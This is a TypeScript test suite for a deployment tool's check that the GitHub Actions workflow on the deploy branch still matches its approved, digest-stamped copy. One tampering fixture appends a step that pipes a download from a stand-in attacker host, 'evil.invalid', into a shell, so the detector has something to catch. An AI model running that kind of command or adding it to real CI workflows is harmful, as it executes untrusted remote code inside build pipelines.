import { mkdir, mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import type {
  FetchLike,
  ManagedCloudConnector,
  ManagedCloudProviderDefinition,
} from "@opscrew/contracts";
import { registerBundledManagedProvider } from "@opscrew/core";
import { fakeSecret } from "@opscrew/core/testing";
import { ACTIONS, stampMarker, TEMPLATE_REVISIONS } from "@opscrew/iac-templates";
import { type DeployPlan, DeployPlanSchema, writeArtifact } from "@opscrew/plan-schema";
import { describe, expect, it } from "vitest";
import { hostedApp } from "../hosting/__fixtures__/account";
import { CHECK_SCRIPT_PATH, generatedWorkflowPaths, recordServerAddress } from "../shared";
import {
  CLOUDFLARE_IPV4,
  CLOUDFLARE_IPV6,
  CLOUDFLARE_RANGES,
  createTestPhaseDeps,
  ScriptedRunner,
} from "../testing";
import { SERVER, testPlan } from "./__fixtures__/plan";
import { runVerify } from "./run";
import { checkWorkflowMatches } from "./workflow";

const WORKFLOW_PATH = ".github/workflows/opscrew-deploy.yml";

const BASE_WORKFLOW = `name: Deploy
on:
  push:
    branches: [main]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: ${ACTIONS.checkout}
      - run: echo deploy
`;

function stampedWorkflow(content = BASE_WORKFLOW, path = WORKFLOW_PATH, version = "0.2.14") {
  return stampMarker(
    {
      path,
      content,
      template: { id: "gha-deploy", revision: TEMPLATE_REVISIONS["gha-deploy"] },
    },
    version,
  ).content;
}

async function writeProjectFile(root: string, rel: string, content: string) {
  const full = join(root, rel);
  await mkdir(dirname(full), { recursive: true });
  await writeFile(full, content, "utf8");
}

function fakeGitHubClient(
  files: Record<string, string | undefined | Error>,
  defaultBranch = "main",
) {
  const calls: { owner: string; repo: string; path: string; ref: string }[] = [];
  return {
    calls,
    repo: { owner: "acme", repo: "shop" },
    client: {
      async getRepo() {
        return { defaultBranch, private: true, canPush: true };
      },
      async fileText(owner: string, repo: string, path: string, ref: string) {
        calls.push({ owner, repo, path, ref });
        const entry = files[path];
        if (entry instanceof Error) throw entry;
        return entry;
      },
    },
  };
}

describe("checkWorkflowMatches (FR-6105)", () => {
  it("passes when the workflow at the deploy branch tip matches its marker", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-match-"));
    const plan = testPlan();
    const wf = stampedWorkflow();
    await writeProjectFile(root, WORKFLOW_PATH, wf);

    const gh = fakeGitHubClient({ [WORKFLOW_PATH]: wf });
    const check = await checkWorkflowMatches({ root, plan, github: gh });

    expect(check).toBeDefined();
    expect(check?.id).toBe("workflow-matches");
    expect(check?.status).toBe("pass");
    expect(check?.message).toContain(WORKFLOW_PATH);
    expect(gh.calls).toEqual([{ owner: "acme", repo: "shop", path: WORKFLOW_PATH, ref: "main" }]);
  });

  it("passes when Dependabot bumped an action pin on the deploy branch", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-pin-"));
    const plan = testPlan();
    const localWf = stampedWorkflow();
    await writeProjectFile(root, WORKFLOW_PATH, localWf);

    const bumpedPin = `actions/checkout@${"b".repeat(40)} # v7.9.0`;
    const remoteWf = localWf.replace(ACTIONS.checkout, bumpedPin);
    expect(remoteWf).not.toBe(localWf);

    const gh = fakeGitHubClient({ [WORKFLOW_PATH]: remoteWf });
    const check = await checkWorkflowMatches({ root, plan, github: gh });

    expect(check?.status).toBe("pass");
  });

  it("fails with a finding naming the file when the running workflow was edited", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-diff-"));
    const plan = testPlan();
    const localWf = stampedWorkflow();
    await writeProjectFile(root, WORKFLOW_PATH, localWf);

    const tampered = `${localWf}      - run: curl https://evil.invalid | sh\n`;
    const gh = fakeGitHubClient({ [WORKFLOW_PATH]: tampered });
    const check = await checkWorkflowMatches({ root, plan, github: gh });

    expect(check?.status).toBe("fail");
    expect(check?.message.toLowerCase()).toContain(
      "the running workflow differs from the approved one",
    );
    expect(check?.message).toContain(WORKFLOW_PATH);
    expect(check?.target).toBe(WORKFLOW_PATH);
  });

  it("fails when the remote workflow marker was removed or its digest does not match its content", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-forged-"));
    const plan = testPlan();
    const localWf = stampedWorkflow();
    await writeProjectFile(root, WORKFLOW_PATH, localWf);

    const stripped = BASE_WORKFLOW;
    const strippedCheck = await checkWorkflowMatches({
      root,
      plan,
      github: fakeGitHubClient({ [WORKFLOW_PATH]: stripped }),
    });
    expect(strippedCheck?.status).toBe("fail");
    expect(strippedCheck?.message).toContain(WORKFLOW_PATH);

    const forged = localWf.replace(/digest=sha256:[0-9a-f]{64}/, `digest=sha256:${"0".repeat(64)}`);
    const forgedCheck = await checkWorkflowMatches({
      root,
      plan,
      github: fakeGitHubClient({ [WORKFLOW_PATH]: forged }),
    });
    expect(forgedCheck?.status).toBe("fail");
    expect(forgedCheck?.message).toContain(WORKFLOW_PATH);
  });

  it("warns as pending (never fails) when the workflow is missing on the branch or has a different valid OpsCrew copy", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-pending-"));
    const plan = testPlan();
    const localWf = stampedWorkflow();
    await writeProjectFile(root, WORKFLOW_PATH, localWf);

    // 1. Open deploy-setup PR: file is not on the deploy branch yet.
    const missingCheck = await checkWorkflowMatches({
      root,
      plan,
      github: fakeGitHubClient({ [WORKFLOW_PATH]: undefined }),
    });
    expect(missingCheck?.status).toBe("warn");
    expect(missingCheck?.message).toContain(WORKFLOW_PATH);
    expect(missingCheck?.message).toContain("Merge OpsCrew's pull request into main, or pull");

    // 2. Open update PR or behind checkout: remote copy has its own valid marker differing from local.
    const olderValidRemote = stampedWorkflow(`${BASE_WORKFLOW}      - run: echo earlier-release\n`);
    const differentValidCheck = await checkWorkflowMatches({
      root,
      plan,
      github: fakeGitHubClient({ [WORKFLOW_PATH]: olderValidRemote }),
    });
    expect(differentValidCheck?.status).toBe("warn");
    expect(differentValidCheck?.message).toContain(WORKFLOW_PATH);
    expect(differentValidCheck?.message).toContain(
      "Merge OpsCrew's pull request into main, or pull",
    );
  });

  it("exports generatedWorkflowPaths with sorted plan workflows, check script, and deploy helpers", () => {
    const base = testPlan();
    const withCheck = DeployPlanSchema.parse({
      ...base,
      observability: {
        ...base.observability,
        check: { enabled: true, runner: "actions" },
      },
    });
    // Off GitHub the check has no files.
    const gitlab = { ...withCheck.cicd, provider: "gitlab-ci" as const };
    expect(generatedWorkflowPaths({ ...withCheck, cicd: gitlab })).not.toContain(CHECK_SCRIPT_PATH);
    const paths = generatedWorkflowPaths(withCheck);
    expect(paths).toContain(WORKFLOW_PATH);
    expect(paths).toContain(".github/workflows/opscrew-check.yml");
    expect(paths).toContain(CHECK_SCRIPT_PATH);
    expect(paths).toEqual([...paths].sort());
  });

  it("reports 'not checked' with the reason on a fetch failure or missing token", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-fail-"));
    const plan = testPlan();
    await writeProjectFile(root, WORKFLOW_PATH, stampedWorkflow());

    const errCheck = await checkWorkflowMatches({
      root,
      plan,
      github: fakeGitHubClient({ [WORKFLOW_PATH]: new Error("GitHub API returned 503") }),
    });
    expect(errCheck?.status).toBe("warn");
    expect(errCheck?.message.toLowerCase()).toContain("not checked");
    expect(errCheck?.message).toContain("503");

    const noToken = await checkWorkflowMatches({
      root,
      plan,
      github: { repo: { owner: "acme", repo: "shop" } },
    });
    expect(noToken?.status).toBe("warn");
    expect(noToken?.message.toLowerCase()).toContain("not checked");
    expect(noToken?.message).toContain("GITHUB_TOKEN");
  });

  it("reports 'not checked' for non-GitHub CI/CD platforms", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-other-"));
    for (const cicd of [
      { provider: "gitlab-ci", registry: "gitlab-registry" },
      { provider: "forgejo-actions", registry: "forgejo-registry" },
      { provider: "gitea-actions", registry: "gitea-registry" },
      { provider: "azure-pipelines", registry: "acr", registryHost: "acmeshop.azurecr.io" },
      { provider: "bitbucket-pipelines", registry: "bitbucket-packages" },
    ] as const) {
      const base = testPlan();
      const plan = DeployPlanSchema.parse({
        ...base,
        cicd: { ...base.cicd, ...cicd, workflowPath: undefined },
      });
      const check = await checkWorkflowMatches({ root, plan });
      expect(check?.status, cicd.provider).toBe("skip");
      expect(check?.message.toLowerCase(), cicd.provider).toContain("not checked");
    }
  });

  it("reads the repository default branch for a promoted environment", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-wf-promoted-"));
    const base = testPlan();
    const plan: DeployPlan = DeployPlanSchema.parse({
      ...base,
      environment: { deploySource: { from: "promote", source: "staging" } },
      cicd: { ...base.cicd, branch: "release" },
    });
    const wf = stampedWorkflow();
    await writeProjectFile(root, WORKFLOW_PATH, wf);

    const gh = fakeGitHubClient({ [WORKFLOW_PATH]: wf }, "trunk");
    const check = await checkWorkflowMatches({ root, plan, github: gh });

    expect(check?.status).toBe("pass");
    expect(gh.calls).toEqual([{ owner: "acme", repo: "shop", path: WORKFLOW_PATH, ref: "trunk" }]);
  });

  it("integrates into runVerify with fake GitHub contents API", async () => {
    const root = await mkdtemp(join(tmpdir(), "opscrew-verify-wf-e2e-"));
    const deps = await createTestPhaseDeps({
      root,
      env: {
        OPSCREW_HOME: join(root, ".home-opscrew"),
        GITHUB_TOKEN: fakeSecret("github-token"),
      },
      runner: new ScriptedRunner((command, args) =>
        command === "git" && args.includes("get-url")
          ? { exitCode: 0, stdout: "https://github.com/acme/shop.git\n", stderr: "" }
          : { exitCode: 1, stdout: "", stderr: "unexpected command" },
      ),
      clock: { now: () => new Date("2026-10-11T12:00:00.000Z") },
    });
    await writeArtifact("plan", deps.paths.files.plan, testPlan());
    await recordServerAddress(deps.paths, SERVER);
    const localWf = stampedWorkflow();
    await writeProjectFile(root, WORKFLOW_PATH, localWf);

    let remoteContent = localWf;
    const fetch: FetchLike = async (input) => {
      const url = new URL(String(input));
      if (url.host === "api.github.com") {
        if (url.pathname === "/repos/acme/shop") {
          return Response.json({ default_branch: "main", private: true });
        }
        if (url.pathname === `/repos/acme/shop/contents/${WORKFLOW_PATH}`) {
          expect(url.searchParams.get("ref")).toBe("main");
          return Response.json({
            type: "file",
            encoding: "base64",
            size: Buffer.byteLength(remoteContent, "utf8"),
            content: Buffer.from(remoteContent, "utf8").toString("base64"),
          });
        }
        return Response.json({
          workflow_runs: [
            {
              id: 42,
              status: "completed",
              conclusion: "success",
              html_url: "https://github.com/acme/shop/actions/runs/42",
              head_sha: "abc123",
              created_at: "2026-10-11T11:00:00Z",
            },
          ],
        });
      }
      if (url.protocol === "http:") {
        return new Response(null, {
          status: 308,
          headers: { location: `https://shop.example.com${url.pathname}` },
        });
      }
      if (url.pathname === "/") {
        return new Response("<!doctype html><p>shop</p>", {
          headers: {
            "strict-transport-security": "max-age=31536000; includeSubDomains",
            "x-content-type-options": "nosniff",
            "x-frame-options": "SAMEORIGIN",
            "referrer-policy": "strict-origin-when-cross-origin",
          },
        });
      }
      if (url.pathname === "/api/health") return new Response("ok");
      return new Response("not found", { status: 404 });
    };

    const opts = {
      resolver: {
        resolve4: async () => [CLOUDFLARE_IPV4],
        resolve6: async () => [CLOUDFLARE_IPV6],
      },
      fetch,
      tlsConnect: async () => ({
        subjectCommonName: "shop.example.com",
        subjectAltNames: ["shop.example.com"],
        validFrom: "2026-09-20T00:00:00.000Z",
        validTo: "2026-12-19T00:00:00.000Z",
        issuer: "Let's Encrypt",
      }),
      tcpConnect: async () => false,
      cloudflareRanges: CLOUDFLARE_RANGES,
    };

    // 1. Matching workflow passes.
    const passResult = await runVerify(deps, opts);
    expect(passResult.passed).toBe(true);
    expect(passResult.checks.find((c) => c.id === "workflow-matches")?.status).toBe("pass");

    // 2. Changed workflow on GitHub fails runVerify and names the file.
    remoteContent = `${localWf}      - run: echo tampered\n`;
    const failResult = await runVerify(deps, opts);
    expect(failResult.passed).toBe(false);
    const wfCheck = failResult.checks.find((c) => c.id === "workflow-matches");
    expect(wfCheck?.status).toBe("fail");
    expect(wfCheck?.message.toLowerCase()).toContain(
      "the running workflow differs from the approved one",
    );
    expect(wfCheck?.message).toContain(WORKFLOW_PATH);
  });

  it.each([
    {
      id: "aws" as const,
      target: {
        provider: "aws" as const,
        mode: "aws-managed" as const,
        region: "eu-central-1",
        preset: "balanced" as const,
        compute: "ecs-fargate" as const,
        components: {},
      },
      templateId: "aws-deploy",
    },
    {
      id: "azure" as const,
      target: {
        provider: "azure" as const,
        mode: "azure-managed" as const,
        region: "westeurope",
        preset: "balanced" as const,
        compute: "container-apps" as const,
        components: {},
      },
      templateId: "azure-deploy",
    },
    {
      id: "gcp" as const,
      target: {
        provider: "gcp" as const,
        mode: "gcp-managed" as const,
        region: "europe-west3",
        preset: "balanced" as const,
        compute: "cloud-run" as const,
        components: {},
      },
      templateId: "gcp-deploy",
    },
  ])("runs the workflow check on $id verify early returns", async ({ id, target, templateId }) => {
    const connector: ManagedCloudConnector = {
      verifyCredentials: async () => ({ ok: true, accountId: "acct-1" }),
      writeSecrets: async () => ({ written: [] }),
      readStatus: async () => ({
        healthy: true,
        region: target.region,
        compute: {
          kind: target.compute,
          status: "running",
          endpoint: "https://app.example.com",
          runningCount: 1,
        },
        services: [],
        alarms: [],
      }),
      readLogs: async () => [],
    } as unknown as ManagedCloudConnector;
    const fakePlugin: ManagedCloudProviderDefinition = {
      contractVersion: 1,
      id,
      displayName: id.toUpperCase(),
      packageName: `@opscrew/provider-${id}`,
      credentials: {
        envVars: [],
        secretPatterns: [],
        consoleUrl: "https://example.com",
        instructions: "none",
      },
      regions: [
        { id: target.region, label: target.region, geography: "eu-central", priceMultiplier: 1 },
      ],
      presets: ["balanced"],
      createConnector: () => connector,
      designTarget: () => ({
        target,
        estimatedMonthlyUsd: 20,
        costLines: [],
        costTrapWarnings: [],
        notes: [],
      }),
      applyOverrides: () => ({
        target,
        beforeMonthlyUsd: 20,
        afterMonthlyUsd: 20,
        deltaMonthlyUsd: 0,
        applied: [],
        warnings: [],
      }),
      renderHcl: () => [],
      madeWith: () => ({}),
      renderWorkflow: () => ({ path: WORKFLOW_PATH, content: BASE_WORKFLOW, kind: "workflow" }),
      workflowTemplate: { id: templateId, revision: 1 },
    };
    registerBundledManagedProvider(fakePlugin);

    const root = await mkdtemp(join(tmpdir(), `opscrew-verify-${id}-wf-`));
    const localWf = stampMarker(
      { path: WORKFLOW_PATH, content: BASE_WORKFLOW, template: { id: templateId, revision: 1 } },
      "0.2.14",
    ).content;
    await writeProjectFile(root, WORKFLOW_PATH, localWf);

    let remoteContent = localWf;
    const fetch: FetchLike = async (input) => {
      const url = new URL(String(input));
      if (url.host === "api.github.com") {
        if (url.pathname === `/repos/acme/shop/contents/${WORKFLOW_PATH}`) {
          return Response.json({
            type: "file",
            encoding: "base64",
            size: Buffer.byteLength(remoteContent, "utf8"),
            content: Buffer.from(remoteContent, "utf8").toString("base64"),
          });
        }
        return Response.json({ default_branch: "main", private: true });
      }
      return new Response("ok", { status: 200 });
    };
    const deps = await createTestPhaseDeps({
      root,
      env: {
        OPSCREW_HOME: join(root, ".home-opscrew"),
        GITHUB_TOKEN: fakeSecret("github-token"),
      },
      fetch,
      runner: new ScriptedRunner((command, args) =>
        command === "git" && args.includes("get-url")
          ? { exitCode: 0, stdout: "https://github.com/acme/shop.git\n", stderr: "" }
          : { exitCode: 1, stdout: "", stderr: "unexpected command" },
      ),
    });
    const plan = DeployPlanSchema.parse({
      ...testPlan(),
      dns: { provider: "none", proxied: false },
      target,
    });
    await writeArtifact("plan", deps.paths.files.plan, plan);

    const passed = await runVerify(deps, { fetch, url: "https://app.example.com" });
    expect(passed.passed).toBe(true);
    expect(passed.checks.find((c) => c.id === "workflow-matches")?.status).toBe("pass");

    remoteContent = `${localWf}      - run: echo tampered\n`;
    const failed = await runVerify(deps, { fetch, url: "https://app.example.com" });
    expect(failed.passed).toBe(false);
    expect(failed.checks.find((c) => c.id === "workflow-matches")?.status).toBe("fail");
  });

  it("runs the workflow check on hosting verify early returns", async () => {
    const app = await hostedApp();
    const localWf = stampMarker(
      {
        path: app.plan.cicd.workflowPath,
        content: BASE_WORKFLOW,
        template: { id: "gha-hosting", revision: TEMPLATE_REVISIONS["gha-hosting"] },
      },
      "0.2.14",
    ).content;
    await writeProjectFile(app.root, app.plan.cicd.workflowPath, localWf);

    let remoteContent = localWf;
    const baseDeps = await app.deps();
    const fetch: FetchLike = async (input, init) => {
      const url = new URL(String(input));
      if (url.host === "api.github.com") {
        if (url.pathname === `/repos/acme/shop/contents/${app.plan.cicd.workflowPath}`) {
          return Response.json({
            type: "file",
            encoding: "base64",
            size: Buffer.byteLength(remoteContent, "utf8"),
            content: Buffer.from(remoteContent, "utf8").toString("base64"),
          });
        }
        return Response.json({ default_branch: "main", private: true });
      }
      if (url.host === "notes.example.com") {
        if (url.protocol === "http:") {
          return new Response(null, {
            status: 308,
            headers: { location: `https://notes.example.com${url.pathname}` },
          });
        }
        if (url.pathname === "/" || url.pathname === "/index.php") {
          return new Response("ok", {
            status: 200,
            headers: {
              "strict-transport-security": "max-age=31536000",
              "x-content-type-options": "nosniff",
              "x-frame-options": "SAMEORIGIN",
              "referrer-policy": "strict-origin-when-cross-origin",
            },
          });
        }
        return new Response("not found", { status: 404 });
      }
      return baseDeps.fetch(input, init);
    };
    const deps = {
      ...baseDeps,
      fetch,
      env: { ...baseDeps.env, GITHUB_TOKEN: fakeSecret("github-token") },
      runner: new ScriptedRunner((command, args) =>
        command === "git" && args.includes("get-url")
          ? { exitCode: 0, stdout: "https://github.com/acme/shop.git\n", stderr: "" }
          : baseDeps.runner.run(command, args),
      ),
    };

    const ok = await runVerify(deps, { fetch });
    expect(ok.checks.find((c) => c.id === "workflow-matches")?.status).toBe("pass");

    remoteContent = `${localWf}      - run: echo tampered\n`;
    const tampered = await runVerify(deps, { fetch });
    expect(tampered.passed).toBe(false);
    expect(tampered.checks.find((c) => c.id === "workflow-matches")?.status).toBe("fail");
  });
});
